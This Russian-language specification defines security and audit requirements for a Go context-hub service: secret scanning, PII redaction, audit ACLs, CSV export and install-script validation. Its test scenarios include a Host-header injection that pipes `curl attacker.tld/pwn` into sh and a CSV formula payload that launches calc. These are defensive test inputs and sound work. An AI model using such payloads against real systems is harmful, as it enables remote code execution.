# Capability: security-and-audit

Контур безопасности и аудита обеспечивает fail-closed блокировку секретов, детерминированное маскирование российских персональных данных (PII), строгий запрет на сохранение чувствительных данных в логах и `audit_events`, идемпотентную дедупликацию и ACL журнала аудита в PostgreSQL, защищенный CSV-экспорт и герметичную изоляцию автоматических тестов от хостового окружения разработчика.

## Requirements

### Requirement: Fail-closed сканирование секретов в internal/security и изоляция серверных зависимостей

Единый пакет `internal/security` (`Scanner`, `NewScanner`, `DetectSecrets`, `SanitizeForIngestion`) MUST объединять стандартный набор правил `github.com/zricethezav/gitleaks/v8/detect` с явными детекторами приватных PEM-ключей (`pem-private-key`), Bearer-токенов (`bearer-token`), явных присваиваний секретов/паролей (`generic-secret-assignment`) и встроенных в URL учетных данных (`url-embedded-credentials`), возвращая метаданные `SecretFinding` (`RuleID`, `Description`, `Line`) без раскрытия самого секретного значения.

Обнаружение секретов MUST работать строго в режиме fail-closed:
- При `s == nil || s.detector == nil` метод `DetectSecrets` MUST немедленно (до проверки пустоты входного текста) возвращать синтетическую блокирующую находку `SecretFinding{RuleID: "scanner-uninitialized", Description: "secret scanner detector is not initialized"}` вместо молчаливого пропуска `gitleaks`. Следовательно, вызов `SanitizeForIngestion` на `nil` или нулевом значении `&Scanner{}` MUST завершаться блокировкой fail-closed (пустая очищенная строка `""` и непустой список находок с `RuleID == "scanner-uninitialized"`).
- Детектор `reExplicitSecret` (`generic-secret-assignment`) MUST покрывать значения длиной от 12 символов, включая Base64-выравнивание (`=`) и типовые символы пунктуации паролей (`!`, `@`, `#`, `$`, `%`, `^`, `&`, `*`, `~`).
- Детектор `url-embedded-credentials` MUST обнаруживать URL с встроенными учетными данными в userinfo секции authority (например, `postgres://<user>:<pass>@host`, `https://<user>:<token>@host`, `redis://:<secret>@host`), не вызывая ложных срабатываний на обычные URL без учетных данных и на адреса электронной почты.
- Все fallback-детекторы на регулярных выражениях (`pem-private-key`, `bearer-token`, `generic-secret-assignment`, `url-embedded-credentials`) MUST вычислять точный 1-based номер строки `Line` (>= 1) для каждого совпадения вместо зашитого `Line: 0`, дедуплицируя находки по паре `(RuleID, Line)`.
- Любое срабатывание блокирует загрузку материалов, спецификаций, предложений, навыков и личных источников в OpenViking/CTX Hub, а также блокирует отправку промптов модели на хуке `BeforeTurn`. Серверные пакеты (`cmd/ctx-serve`, `internal/api`, `internal/jobs`, `internal/mcp`, `internal/sources/*`) MUST использовать `internal/security` и MUST NOT импортировать `internal/harness`.

#### Scenario: Найденный секрет блокирует загрузку в OpenViking и промпт на BeforeTurn без раскрытия значения
- **GIVEN** текст документа или пользовательского промпта, содержащий приватный PEM-ключ или заголовок `Authorization: Bearer <token>`
- **WHEN** вызывается `Scanner.SanitizeForIngestion` перед публикацией в OpenViking/CTX Hub или `Engine.Handle` на событии `BeforeTurn`
- **THEN** загрузка и вызов модели блокируются в режиме fail-closed с указанием `RuleID`, а исходное значение секрета не возвращается и не логируется

#### Scenario: Серверные пакеты изолированы от internal/harness
- **GIVEN** дерево пакетов `internal/api`, `internal/jobs`, `internal/mcp` и `internal/sources/...`
- **WHEN** выполняется проверка зависимостей (`ctx agent arch check` или `go list`)
- **THEN** ни один серверный пакет не импортирует `internal/harness`, используя `internal/security` для сканирования секретов и маскирования PII

#### Scenario: Nil или неинициализированный Scanner блокирует обработку fail-closed
- **GIVEN** указатель `(*Scanner)(nil)` или нулевое значение `&Scanner{}` (с `detector == nil`) и чистый или пустой входной текст
- **WHEN** вызываются `DetectSecrets` или `SanitizeForIngestion`
- **THEN** `DetectSecrets` возвращает `SecretFinding{RuleID: "scanner-uninitialized", Description: "secret scanner detector is not initialized"}`
- **AND** `SanitizeForIngestion` возвращает пустую строку `""` и непустой список находок, блокируя операцию fail-closed

#### Scenario: Явные секреты с Base64/пунктуацией и учетные данные в URL блокируются с 1-based номером строки
- **GIVEN** инициализированный `Scanner` и многострочный текст, где на строке 2 указано присваивание пароля с пунктуацией (`password=<12+-char-with-punctuation>`), на строке 4 указано присваивание Base64-ключа с выравниванием `=` (`api_key=<base64-value>=`), а на строке 6 указан URL с встроенными учетными данными (`postgres://<user>:<pass>@db.internal:5432/ctx` или `https://<user>:<token>@git.example.com/repo.git`)
- **WHEN** вызывается `Scanner.DetectSecrets` и `Scanner.SanitizeForIngestion`
- **THEN** возвращаются находки `generic-secret-assignment` с `Line: 2` и `Line: 4` и `url-embedded-credentials` с `Line: 6` без раскрытия значений секретов
- **AND** `SanitizeForIngestion` возвращает пустую очищенную строку `""`

#### Scenario: Безопасные URL без учетных данных не вызывают ложных срабатываний
- **GIVEN** инициализированный `Scanner` и текст, содержащий `https://docs.example.com/guide`, `postgres://db.internal:5432/ctx` и обычный адрес электронной почты `<user>@<domain>`
- **WHEN** вызывается `Scanner.DetectSecrets`
- **THEN** список находок секретов пуст (`len(findings) == 0`)

### Requirement: Детерминированное маскирование российских персональных данных (PII)

Функция `security.RedactPII` (и `security.RedactPIIWithStats`) SHALL детерминированно заменять российские персональные идентификаторы и контактные данные на стабильные заглушки до сохранения в общий контекст, публикации в OpenViking или выгрузки в CSV: 20-значные банковские счета (`[REDACTED:ACCOUNT]`), 16-значные номера карт (`[REDACTED:CARD]`), СНИЛС (`[REDACTED:SNILS]`), паспортные реквизиты (`[REDACTED:PASSPORT]`), ОГРН (`[REDACTED:OGRN]`), ИНН (`[REDACTED:INN]`), адреса электронной почты (`[REDACTED:EMAIL]`) и российские номера телефонов (`[REDACTED:PHONE]`).

Регулярные выражения PII MUST соблюдать строгие границы слов и чисел:
- Шаблон `rePhoneRU` MUST ограничивать левую и правую границы так, чтобы числовые идентификаторы и временные метки длиной от 12 цифр, содержащие цифру `8` с последующими 10 цифрами (например, `<prefix>8<10-digits>`), не маскировались ложно, при сохранении маскирования валидных российских телефонов с `+7` и `8`.
- Шаблоны `reINN` и `reOGRN` MUST использовать границы слов, корректные для кириллицы и латиницы в Go RE2, а также правую цифровую границу, чтобы английские или русские слова с подстрокой `inn`/`ogrn` (например, слово `"beginning"` перед 10-значным числом) и префиксы более длинных чисел (13+ цифр после ИНН, 16+ цифр после ОГРН) не маскировались ложно.
- WHEN входной текст содержит СНИЛС с пробельным разделителем (включая пробел, табуляцию или перенос строки `\n`, например `NNN-NNN-NNN CC` или `NNN-NNN-NNN\nCC`) либо дефисным разделителем (`NNN-NNN-NNN-CC`) перед 2-значным контрольным числом, шаблон `reSNILS` MUST поддерживать разделитель `[\s\-]` и MUST требовать цифровых/словесных границ (`\b`) с обеих сторон, исключая ложные срабатывания на более длинные числовые последовательности (`NNNN-NNN-NNN-CC`, `NNN-NNN-NNN-CCC`).
- Метод `SanitizeForIngestion` MUST сначала выполнять fail-closed проверку на секреты и возвращать очищенный от PII текст только при нулевом числе найденных секретов.

#### Scenario: Текст с российскими PII заменяется на стабильные заглушки
- **GIVEN** строка с email, российским телефоном формата `+7 (XXX) XXX-XX-XX`, СНИЛС, ИНН, номером карты и 20-значным счетом без секретов
- **WHEN** вызывается `Scanner.SanitizeForIngestion`
- **THEN** возвращается пустой список `SecretFinding`, а все персональные данные заменены на `[REDACTED:EMAIL]`, `[REDACTED:PHONE]`, `[REDACTED:SNILS]`, `[REDACTED:INN]`, `[REDACTED:CARD]` и `[REDACTED:ACCOUNT]`

#### Scenario: СНИЛС маскируется как с пробелом, так и с дефисом перед контрольным числом
- **GIVEN** текст, содержащий СНИЛС в обоих форматах: с пробелом (`NNN-NNN-NNN CC`) и с дефисом (`NNN-NNN-NNN-CC`) перед 2-значной контрольной суммой
- **WHEN** вызывается `security.RedactPIIWithStats`
- **THEN** оба значения заменены на `[REDACTED:SNILS]` и `stats["SNILS"] == 2`

#### Scenario: Многострочный СНИЛС с переносом строки перед контрольным числом маскируется fail-closed
- **GIVEN** текст, содержащий обфусцированный переносом строки СНИЛС (`"123-456-789\n01"` или `"СНИЛС:\n123-456-789\n00"`)
- **WHEN** вызывается `security.RedactPIIWithStats` (в том числе при fail-closed проверке PII в `POST /api/v1/pages`)
- **THEN** многострочный СНИЛС заменяется на `[REDACTED:SNILS]` с `stats["SNILS"] == 1`, а сырое значение не сохраняется и не пропускается через PII-фильтр

#### Scenario: Длинные числовые ID, английские слова с подстрокой inn и числа неверной длины не маскируются ложно
- **GIVEN** технический текст, содержащий 12+ значные числовые идентификаторы/временные метки с `8` и 10 последующими цифрами, фразу со словом `"beginning"` перед 10-значным числом, `ИНН` с 13-значным числом, `ОГРН` с 16-значным числом и СНИЛС-подобные последовательности с лишней ведущей или хвостовой цифрой (`NNNN-NNN-NNN-CC`, `NNN-NNN-NNN-CCC`)
- **WHEN** вызывается `security.RedactPIIWithStats`
- **THEN** исходная строка возвращается без изменений и карта статистики `stats` пуста

### Requirement: Запрет сырых PII, токенов, PAT и промптов в логах и audit_events с SQL ACL

Обычные логи сервисов, таблица `audit_events`, события SSE, сводки активности и сигналы `WakeSignal` MUST NOT содержать сырые PII, учетные данные, Bearer-токены, API-ключи, Confluence PAT, cookie веб-сессий, содержимое файлов или промпты моделей; допустимы только криптографические хэши (`file_sha256`, `command_sha256`, `payload_hash`), идентификаторы (`actor_id`, `session_id`, `producer_id`, `event_id`), канонические пути и принятые решения. В PostgreSQL столбец `audit_events.audience` MUST быть ограничен условием `CHECK (audience IN ('team', 'restricted'))`, а выборка `ListAuditEvents` при `EnforceACL=true` MUST применять фильтрацию видимости на уровне SQL до оператора `LIMIT` (fail-closed при пустом `ViewerActorID`: видны только `team`; обычный участник видит `team` и собственные `restricted`; `admin` видит все записи).

#### Scenario: SQL ACL до LIMIT не позволяет чужим restricted-событиям вытеснить видимые записи
- **GIVEN** в PostgreSQL записаны 1 собственная `restricted`-запись `dev-1`, 1 общая `team`-запись и 205 чужих `restricted`-записей `dev-2`
- **WHEN** вызывается `ListAuditEvents` с `EnforceACL=true` и `Limit=10` для `dev-1`, для пустого `ViewerActorID` и для `admin`
- **THEN** `dev-1` получает ровно 2 видимые записи, пустой `ViewerActorID` получает только 1 `team`-запись, `admin` получает 10 новейших записей, а недопустимое значение `audience` отклоняется ограничением `CHECK`

#### Scenario: Секреты, токены и тексты сообщений не утекают в audit_events
- **GIVEN** операции создания/отзыва токена, закрытия страницы действий с причиной и публикации сообщений задач
- **WHEN** `ctx-serve` фиксирует соответствующие события в `audit_events`
- **THEN** записи содержат только идентификаторы, пути, решения и метаданные и не содержат сырых токенов, их хэшей-секретов, промптов или текстов сообщений

### Requirement: Дедупликация audit_events по (producer_id, event_id), проверка продюсеров и индексы

Таблица `audit_events` в PostgreSQL MUST поддерживать частичный уникальный индекс `idx_audit_events_producer_event` по `(producer_id, event_id) WHERE producer_id <> '' AND event_id <> ''` для идемпотентной дедупликации, а также индексы `idx_audit_events_session (session_id, occurred_at DESC)` и `idx_audit_events_occurred (occurred_at DESC, id DESC)`. Метод `InsertAuditV1Batch` MUST проверять активность не-viewer актора и привязку `producer_id -> actor_id` в таблице `audit_producers`, вставлять события с `ON CONFLICT DO NOTHING` и при конфликте проверять равенство `payload_hash`, возвращая `ErrAuditCollision` при подмене полезной нагрузки для того же `(producer_id, event_id)`.

#### Scenario: Повторная доставка пакета audit.v1 идемпотентна, а подмена payload_hash отклоняется
- **GIVEN** зарегистрированный активный продюсер в `audit_producers` и пакет событий `audit.v1` с парой `(producer_id, event_id)` и `payload_hash = H1`
- **WHEN** `InsertAuditV1Batch` вызывается повторно с тем же `H1`, а затем с тем же `(producer_id, event_id)`, но измененным `payload_hash = H2`
- **THEN** повтор с `H1` подтверждается без создания дубликата строки в `audit_events`, а запрос с `H2` откатывается с ошибкой `ErrAuditCollision`

### Requirement: Потоковый CSV-экспорт аудита с нейтрализацией OWASP CSV formula injection

Эндпоинт `GET /api/v1/audit/export.csv` (`export-audit-events-csv`) MUST допускать только активного актора с ролью `admin` (`401` без авторизации, `403` для не-администратора), валидировать RFC3339-границы `from` и `to` (`from <= to`), выполнять префетч первого батча (500 строк) до отправки статуса `200 OK` и отдавать данные потоково через курсор `(occurred_at, id)` с заголовками `Content-Type: text/csv; charset=utf-8`, `Content-Disposition: attachment; filename="audit-export.csv"` и `Cache-Control: no-store`. Каждое строковое поле CSV-строки MUST проходить через `security.RedactPII` и `sanitizeCSVCell`, добавляющую префикс `'` к ячейкам, начинающимся с `=`, `+`, `-`, `@`, `\t` или `\r` (включая случаи после ведущих пробелов или управляющих символов), для нейтрализации атак OWASP CSV formula injection.

#### Scenario: CSV-экспорт доступен только admin, маскирует PII и нейтрализует формулы OWASP
- **GIVEN** события аудита, содержащие email и опасные значения вида `=CMD|' /C calc'!A0`, `+1+1` и `  @SUM(A1:A2)`
- **WHEN** к `GET /api/v1/audit/export.csv` обращается обычный участник, а затем администратор
- **THEN** обычный участник получает HTTP `403 Forbidden`, а администратор получает потоковый CSV с `Cache-Control: no-store`, маскированным `[REDACTED:EMAIL]` и префиксом `'` перед всеми формулоподобными ячейками

### Requirement: Герметичная изоляция тестов от хостового ~/.ctx, .worktrees/ и живого control-plane

Наборы тестов, обращающиеся к пользовательскому конфигу, учетным данным, сокетам демона или состоянию worktree (`cmd/ctx/testmain_test.go`, `internal/ctxclient/testmain_test.go` и модульные тесты), MUST изолировать `HOME`, `CTX_HOME` и `XDG_CONFIG_HOME` во временных каталогах (`os.MkdirTemp` / `t.TempDir()`), очищать переменные окружения путей и токенов (`SDD_CONFIG_PATH`, `SDD_CREDENTIALS_PATH`, `SDD_HARNESS_SOCK`, `SDD_HARNESS_STATE_DIR`, `SDD_SOURCES_STATE_DIR`, `OWA_COOKIES_PATH`, `SDD_AUTH_TOKEN`, `SDD_TOKEN`, `SDD_API_KEY`, `SDD_ACTOR_ID`) и фиксировать `CONTROL_PLANE_URL` и `SDD_CONTROL_PLANE_URL` на недоступный локальный адрес (`http://127.0.0.1:1`). Тесты MUST NOT читать или изменять хостовый `~/.ctx`, рабочие каталоги `.worktrees/` или локальный `control-plane` разработчика (`127.0.0.1:8799`), а интеграционные тесты PostgreSQL 17 SHALL выполняться исключительно против одноразовой БД (`SDD_TEST_POSTGRES_DSN` или временный контейнер `postgres:17` с обязательным удалением).

#### Scenario: TestMain в cmd/ctx и internal/ctxclient предотвращает обращения к хостовой среде
- **GIVEN** запущенный на хосте разработчика `control-plane` на `http://127.0.0.1:8799` и заполненный `~/.ctx/`
- **WHEN** запускается `go test ./cmd/ctx/... ./internal/ctxclient/...`
- **THEN** `HOME` и `CTX_HOME` указывают на временный каталог с последующей очисткой, `CONTROL_PLANE_URL` и `SDD_CONTROL_PLANE_URL` равны `http://127.0.0.1:1`, и прогон тестов не изменяет `~/.ctx/` и не создает записей в живом `control-plane`

### Requirement: Санитизация секретов и URL userinfo в ответах `/api/v1/sources`

Эндпоинты `GET /api/v1/sources` и `POST /api/v1/sources` (`internal/api/routes_sources.go`) MUST рекурсивно санитизировать карту `Source.Config` перед сериализацией HTTP-ответа, не изменяя сохраненную в хранилище конфигурацию источника:
- Любые ключи учетных данных (`pat`, `password`, `passwd`, `token`, `secret`, `api_key`, `apikey`, `private_key`, `authorization`, `cookie`, `credential`, без учета регистра) с непустыми значениями MUST заменяться на `"[REDACTED]"`.
- Любые строковые значения (включая вложенные карты и срезы), представляющие URL с встроенным userinfo (например, `https://<user>:<cred>@<host>/repo.git` или `https://<cred>@<host>/...`), MUST очищаться от userinfo перед возвратом клиенту.

#### Scenario: GET /api/v1/sources маскирует Confluence PAT, пароли и userinfo в URL
- **GIVEN** в хранилище зарегистрирован источник `confluence_dc` с `config.pat`, `config.password`, `config.token`, `config.secret` и URL `https://<user>:<cred>@confluence.example/org/repo.git`
- **WHEN** аутентифицированный клиент вызывает `GET /api/v1/sources`
- **THEN** в ответе все секретные ключи заменены на `"[REDACTED]"`, userinfo удален из URL (`https://confluence.example/org/repo.git`), а несекретные поля (например, `space_key`, `branch`) сохраняются без изменений

#### Scenario: POST /api/v1/sources возвращает санитизированный Config при сохранении реального в store
- **GIVEN** администратор отправляет `POST /api/v1/sources` с `config.pat = "<redacted-credential>"` и `config.url = "https://<user>:<cred>@confluence.example/repo.git"`
- **WHEN** обработчик сохраняет источник и формирует HTTP-ответ `200 OK`
- **THEN** HTTP-ответ не содержит исходное значение `config.pat` и userinfo из URL, при этом в хранилище сохранена исходная конфигурация для фоновых воркеров синхронизации

### Requirement: Защита `GET /install.sh` от Host-header shell injection

Эндпоинт `GET /install.sh` (`cmd/ctx-serve/downloads.go`) MUST валидировать заголовок `req.Host` по строгому allowlist (валидный RFC 3986 hostname, IPv4 или IPv6 в квадратных скобках с опциональным числовым портом `1..65535`) до подстановки `origin` в шаблон shell-скрипта. Любой пустой или содержащий метасимволы оболочки, кавычки, пробелы, `$`, обратные кавычки, `;`, `|`, `&`, `/`, `\`, `@`, `?`, `#` или управляющие символы заголовок `Host` MUST отклоняться со статусом HTTP `400 Bad Request` без генерации скрипта.

#### Scenario: Поддельный Host с shell injection отклоняется с HTTP 400
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с заголовком `Host: evil.local"; curl attacker.tld/pwn | sh; #` или `Host: $(id).local`
- **THEN** сервер отвечает HTTP `400 Bad Request` и не возвращает тело `text/x-shellscript`

#### Scenario: Валидный Host с портом или IPv6 формирует корректный скрипт установки
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с `Host: hub.internal:8080` или `Host: [::1]:8799`
- **THEN** сервер отвечает HTTP `200 OK` и подставляет точный валидированный `ORIGIN` в скрипт

### Requirement: Защита от Actor Spoofing в `POST /api/v1/admissions`

Эндпоинт `POST /api/v1/admissions` (`internal/api/routes_audit.go`) MUST требовать аутентифицированного актора (`401 Unauthorized` при отсутствии) и MUST безусловно перезаписывать `adm.ActorID = actor.ID` из аутентифицированного контекста запроса, полностью игнорируя значение `actor_id`, переданное клиентом в JSON-теле.

#### Scenario: Попытка подмены actor_id в POST /api/v1/admissions перезаписывается серверным актором
- **GIVEN** аутентифицированный участник `dev-1` с ролью `member`
- **WHEN** `dev-1` отправляет `POST /api/v1/admissions` с полем `"actor_id": "admin-1"` в теле запроса
- **THEN** сохраненная запись допуска в хранилище и возвращенный JSON содержат `"actor_id": "dev-1"`

### Requirement: Fail-closed сканирование секретов и валидация URI в `POST /api/v1/repos/register`

Эндпоинт `POST /api/v1/repos/register` (`internal/api/repos_api.go`) MUST сканировать все элементы `RemoteURLs` и полезную нагрузку `ArchitectureJSON` через `deps.Scanner` в режиме fail-closed (`503 Service Unavailable` при `deps.Scanner == nil`, `422 Unprocessable Entity` при обнаружении секретов или встроенных учетных данных в URL) до сохранения записи репозитория. При синхронизации спецификаций `in.Body.Specs` обработчик MUST валидировать каждый сформированный `VikingURI` через `openviking.ValidateResourceURI` и возвращать `422 Unprocessable Entity` при невалидном или traversal-URI до вызова `UpsertMaterial`.

#### Scenario: Секрет в RemoteURLs или ArchitectureJSON блокирует регистрацию репозитория
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с токеном в `remote_urls` или в `architecture_json`
- **THEN** сервер отклоняет запрос с HTTP `422 Unprocessable Entity` и не сохраняет запись репозитория в хранилище

#### Scenario: Невалидный или traversal-URI спецификации отклоняется через ValidateResourceURI
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с `slug = "../../evil"` или `repo_id`, формирующим недопустимый `viking://` URI
- **THEN** проверка `openviking.ValidateResourceURI` отклоняет запрос с HTTP `422 Unprocessable Entity` до вызова `UpsertMaterial`

### Requirement: Верификация артефакта GitHub Pages по актуальному генератору scripts/gen_pages.go

Тест конфигурации релизов и GitHub Pages `TestGitHubReleaseAndPagesConfiguration` (`cmd/ctx-serve/github_installer_test.go`) MUST NOT требовать наличия удаленного устаревшего файла `docs/site/index.html`. Вместо этого тест MUST проверять отсутствие `docs/site/index.html` в репозитории (синхронно с `scripts/gen_pages_test.go`) и проверять актуальный артефакт GitHub Pages, собираемый генератором `scripts/gen_pages.go` в герметичный временный каталог `t.TempDir()` через `os/exec` с явным срезом аргументов (без shell-интерполяции и без записи в дерево репозитория).

Сгенерированный артефакт GitHub Pages MUST содержать:
- `index.html`, включающий ссылки на установщики `install.sh` и `install.ps1`;
- файлы `install.sh` и `install.ps1`, побайтно совпадающие с `scripts/install.sh` и `scripts/install.ps1`;
- файл `.nojekyll` и валидный непустой `search-index.json`.

Все действующие проверки `Makefile`, `.github/workflows/release.yml`, `.github/workflows/pages.yml` и `scripts/install.ps1` в `TestGitHubReleaseAndPagesConfiguration` MUST сохраняться без ослабления. Локальная цель `make test` (`Makefile`) и джоба `test-and-spec` (`.github/workflows/ci.yml`) MUST запускать `go test -race -tags pagesgen ./scripts` наряду с `go test -race ./...`, чтобы тесты генератора Pages и тесты `cmd/ctx-serve` выполнялись совместно.

#### Scenario: Генератор GitHub Pages собирает актуальный артефакт с install.sh и install.ps1 в t.TempDir()
- **GIVEN** репозиторий без устаревшего файла `docs/site/index.html` и актуальный генератор `scripts/gen_pages.go`
- **WHEN** выполняется `TestGitHubReleaseAndPagesConfiguration` (`go test -race ./cmd/ctx-serve -run TestGitHubReleaseAndPagesConfiguration`)
- **THEN** проверка подтверждает отсутствие `docs/site/index.html`, запускает `go run ./scripts/gen_pages.go` в `t.TempDir()`, подтверждает наличие `install.sh` и `install.ps1` в сгенерированном `index.html`, точное совпадение скопированных `install.sh` и `install.ps1`, наличие `.nojekyll` и валидного `search-index.json`, а также не оставляет артефактов в рабочем дереве репозитория

#### Scenario: Появление устаревшего docs/site/index.html или дефект артефакта Pages отклоняются fail-closed
- **GIVEN** изолированный тестовый каталог репозитория с восстановленным устаревшим файлом `docs/site/index.html` либо сгенерированный артефакт Pages, в котором отсутствует `install.ps1`, отсутствует ссылка `install.sh` в `index.html` или содержимое `install.sh` расходится с `scripts/install.sh`
- **WHEN** выполняется функция валидации конфигурации и артефакта GitHub Pages
- **THEN** проверка завершается с ошибкой fail-closed, явно указывающей конкретное нарушение (наличие устаревшего `docs/site/index.html`, отсутствие обязательного файла/маркера или расхождение установщика)

#### Scenario: Полный прогон make test и CI включает тесты scripts с тегом pagesgen
- **GIVEN** файлы `Makefile` и `.github/workflows/ci.yml`
- **WHEN** выполняется проверка конфигурации CI и цели `make test` (`internal/openspec/ci_lint_config_test.go`) или запускается `go test -race -tags pagesgen ./scripts`
- **THEN** `Makefile` (`test`) и `.github/workflows/ci.yml` (`test-and-spec`) содержат команду `go test -race -tags pagesgen ./scripts`, а все тесты `scripts/gen_pages_test.go` проходят успешно совместно с `go test -race ./...`

### Requirement: Отсутствие уязвимостей вызываемого кода в зависимостях Go (govulncheck)

Манифест зависимостей `go.mod` и контрольные суммы `go.sum` (включая директиву версии Go при наличии уязвимостей стандартной библиотеки) MUST поддерживаться в состоянии, при котором `govulncheck ./...` завершается с кодом возврата `0` и нулем найденных уязвимостей в вызываемом коде.

Устранение результатов `govulncheck` MUST выполняться обновлением затронутых прямых или транзитивных модулей (либо patch-версии Go) и синхронизацией `go mod tidy`; проект MUST NOT отключать вызов `govulncheck ./...` в `Makefile` (`make lint` / `make check`) или джобу `vulncheck` в `.github/workflows/ci.yml` и MUST NOT скрывать уязвимости вызываемого кода путем подавления или обхода сканера.

После обновления зависимостей MUST успешно выполняться полный цикл проверок: `make check` (`golangci-lint`, `govulncheck ./...`, `go vet ./...`, `go test -race ./...`, `go test -race -tags pagesgen ./scripts`, `ctx spec validate --dir .`) и проверка архитектурных границ `ctx agent arch check --dir .`, с сохранением инварианта чистого Go, двух бинарников `cmd/ctx`/`cmd/ctx-serve` и `stdlib_only` пакетов.

#### Scenario: govulncheck и make check завершаются успешно с нулем уязвимостей в вызываемом коде
- **GIVEN** обновленные `go.mod` и `go.sum` с устраненными 7 уязвимостями вызываемого кода и совмещенная проверка GitHub Pages
- **WHEN** разработчик или CI запускает `govulncheck ./...` и `make check`
- **THEN** `govulncheck ./...` завершается с кодом возврата `0` и сообщает об отсутствии уязвимостей в вызываемом коде, а `make check` проходит без ошибок на всех этапах (`lint`, `test`, `spec-validate`)

#### Scenario: Отсутствие или поломка сканирования vulncheck отклоняется тестами контракта CI
- **GIVEN** конфигурация `Makefile` и `.github/workflows/ci.yml`
- **WHEN** выполняется проверка контракта линтеров и CI (`TestMakefileLintTargetAndMissingToolDiagnostic`, `TestGitHubActionsCIWorkflow`)
- **THEN** подтверждается наличие `govulncheck` в цели `make lint` и обязательной джобы `vulncheck` с `govulncheck ./...` в `.github/workflows/ci.yml` при минимальных правах `permissions: contents: read`; удаление или отключение проверки приводит к падению теста

#### Scenario: Обновление зависимостей сохраняет C3-границы архитектуры и stdlib_only пакеты
- **GIVEN** обновленный граф модулей в `go.mod` и `go.sum`
- **WHEN** выполняется `ctx agent arch check --dir .`
- **THEN** проверка C3-границ завершается успешно без нарушений `allowed_imports` и `stdlib_only` для `internal/hookwire`, `internal/ctxpaths`, `internal/adapters/...` и корневого пакета `.`

### Requirement: Устойчивый слив `audit_spool` без заклинивания на placeholder `actor_id` и битых записях
Надежный локальный буфер аудита (`internal/harness/audit_spool.go`) и цикл отправки `CTX Daemon` (`internal/harness/daemon.go`) SHALL предотвращать вечное заклинивание очереди (head-of-line blocking) без ослабления серверной защиты от спуфинга:
- при передаче подтвержденного сервером не-placeholder `authActorID` метод `FlushOnceForActor` перепривязывает локальные записи с placeholder-значениями `actor_id` (`""`, `"unknown"`, `"dev"`, `"agent-host"`) на `authActorID` и пересчитывает их канонический RFC 8785 `payload_hash`, сохраняя исходные `event_id` и `occurred_at`;
- синтаксически поврежденные файлы буфера и записи, принадлежащие другому не-placeholder пользователю (при известном `authActorID`), изолируются в локальный каталог `audit_spool/quarantine/` (с правами `0700`/`0600`) вместо молчаливого удаления или вечной блокировки валидных событий, а счетчик карантина отображается в `ctx audit status` / `ctx agent audit`;
- если сервер возвращает `HTTP 403` на пачку, где все события уже соответствуют `authActorID`, батч удерживается fail-closed без помещения в карантин;
- `refreshSessionFromDisk` не перезаписывает реальный `s.ActorID` значением-заглушкой из `.ctx/session.json`, а `UnlockCmd` и `AuditReconcileCmd` определяют реального оператора через `CTX Hub` (`/api/v1/me`) или `config.yaml` до записи `audit.reconcile`;
- `auditLoop` отправляет батчи до `100` событий и при наличии бэклога продолжает слив с короткой паузой (`50ms`) вместо двухсекундного ожидания между каждым батчем.

#### Scenario: Старые записи с placeholder `actor_id` и битый файл не блокируют доставку валидных событий
- **GIVEN** буфер `audit_spool` содержит битый JSON-файл, старую запись с `actor_id="dev"` и валидную запись с `actor_id="admin"`
- **WHEN** `CTX Daemon` вызывает `FlushOnceForActor` с подтвержденным `authActorID="admin"` против строгого валидатора `audit.v1`
- **THEN** битый файл перемещается в `audit_spool/quarantine/`, запись с `"dev"` пересчитывается с `actor_id="admin"` и валидным RFC 8785 `payload_hash`, обе валидные записи получают точное подтверждение сервера и удаляются из `events/`
- **AND** `PendingCount()` становится `0`, а `QuarantinedCount()` равен `1`

#### Scenario: Отзыв `producer_id` удерживает валидный батч fail-closed без карантина
- **GIVEN** буфер `audit_spool` содержит валидные записи с `actor_id="admin"`, а сервер отклоняет `POST /api/v1/audit/batch` с `HTTP 403`
- **WHEN** вызывается `FlushOnceForActor` с `authActorID="admin"`
- **THEN** метод возвращает ошибку `HTTP 403`, все валидные записи остаются в `events/` и `QuarantinedCount()` остается `0`
